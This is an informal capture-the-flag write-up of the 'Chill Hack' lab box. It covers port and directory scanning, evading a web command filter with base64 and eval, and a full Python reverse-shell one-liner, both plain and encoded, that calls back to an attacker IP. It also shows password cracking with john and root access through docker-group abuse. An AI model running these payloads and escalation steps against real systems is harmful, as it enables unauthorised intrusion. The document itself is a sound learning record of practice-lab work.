---
id: ChillHack
aliases: []
tags: []
---

# Chill Hack WriteUp?

---

### Nmap
> Chill Hack? I hope so, alright let's start with Nmap
> ![[Pasted image 20260513152652.png]]
> Ftp, ssh, http well usually thing ftp or http will be good service to get more information, it run linux so i wonder if i can use copy fail in here, anyway let's check what we have in the web
> Wow gamble web, i mean it look like gamble web

### Feroxbuster
> After take a look in that web i use Feroxbuster and yeb get a good thing
>![[Pasted image 20260513153601.png]]
> Secret folder in gamble web what a great
> ![[Pasted image 20260513153726.png]]
> Yeb we can even make command :v
![[Pasted image 20260513153848.png]]
> It seem have filter for some specify command huh interesting so we need to test which command can and can not use then we can know more about the filter
> I open burp and send decode it pass but nothing happen so i have a idea (i try `echo` and `base64` it pass also) what if we decode command is filtered to base64 then decode it in shell  and make it execute
> bash is ban, it seem not zsh shell but eval work great so you can try `eval "$(echo 'bHM=' | base64 -d)"` that will execute `ls` command, time to get shell
> at first i try Netcat but well after check they seem don't have necat yet so i check python3 for sure and good they have it so we will have shell via python3 that will look like something like(oh be sure run netcat listening before something like `nc -nvlp 4444`):
> Not decode yet(change to your IP and same port you chose for netcat then encode it to base64)
> ```
> eval "$(echo 'python3 -c 'import socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.connect(("192.168.148.176",4444)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); subprocess.call(["/bin/sh","-i"])''| base64 -d)"
> ```
> And encode will look like:
> ```
> eval "$(echo 'cHl0aG9uMyAtYyAnaW1wb3J0IHNvY2tldCxzdWJwcm9jZXNzLG9zOyBzPXNvY2tldC5zb2NrZXQoc29ja2V0LkFGX0lORVQsc29ja2V0LlNPQ0tfU1RSRUFNKTsgcy5jb25uZWN0KCgiMTkyLjE2OC4xNDguMTc2Iiw0NDQ0KSk7IG9zLmR1cDIocy5maWxlbm8oKSwwKTsgb3MuZHVwMihzLmZpbGVubygpLDEpOyBvcy5kdXAyKHMuZmlsZW5vKCksMik7IHN1YnByb2Nlc3MuY2FsbChbIi9iaW4vc2giLCItaSJdKSc='| base64 -d)"
> ```
> ![[Pasted image 20260513162142.png]]
> We have  file to run with apaar it seem can run command if we add in message? yeb and local file is the user flag (you want do `sudo -u apaar /home/apaar/.helpline.sh` to have apaar privilege)![[Pasted image 20260513170442.png]]
> I want to earn shell with apaar priv but since we can't see error message (`2>/dev/null` make it) so i don't really know the problem well it does matter cause we can use that code to execute command
> ..... how to get root..... well i stuck so fk long... so i need come to writeup for idea then i see they read php file involve to hacker page pop-up when you make filtered command remember? I well don't even think to check it even i check really much thing hzz (oh i how this guy do it to bypass filtered much more simple maybe i should make properly write-up after read other write-up after all this is just made for me). Okay with this idea we will continue to get root shell (i don't think it is chill-hack now)
> After a awhile to find that hacker.php file and download it's image and try to make the image more brightness cause i think that is what they mean but nope it hide a backup.zip file and it require password hzz
> Okay we will try brute force it with john first `zip2john <zip_file> <john_file>` then `john -w /usr/share/wordlists/rockyou.txt <john_file>` at first i though it not working but well after use `john --show <john_file>` i got the source_code.php it use base64 to encode the password so we just need to decode it and got the password, it is root password? Nah well i don't talk who exactly but if you use `base64 -d pass.txt` and see **%** in the end ignore it :v thank chatgpt at lease not root but still good
> Btw you can change to ssh for better experiment or you can try:
> `export TERM=xterm` for enable `clear`
> `Ctrl + z` to backgroud
> `stty raw -echo; fg` i don't remember what is does but it help we can use tab for full word and use arrow key really useful (disable echo in terminal or st?)
> Well i expect we can get something in this guy folder but why nothing why i feel it so meaningless to get this guy privs now :v... how to get root:/
> ![[Pasted image 20260514193042.png]]
> You see it i just run linpeas with the hope if i run in different user maybe something new but not much hope but wow that is what yellow highlight i want to see ok let's find out how to utilize it
> I check [HackTricks](https://hacktricks.wiki/en/network-services-pentesting/2375-pentesting-docker.html) web i you see here is how to get privilege escalation
> ![[Pasted image 20260514194759.png]]
![[Pasted image 20260514195239.png]]
> I also use this but it seem not working so i read the document more carefully? Nope i ask chatgpt what is this bug i it say are you stupid or something it not have ubuntu then try something else it have, well in sum you want to check what image it have by `docker images` **hello-world** yeb of course not this one the correct command is `docker run -it -v /:/host/ alpine:latest chroot`(i try hello-world first:3)
![[Pasted image 20260514200928.png]]
> Yeb i like it :') it take me 2 day thank you man
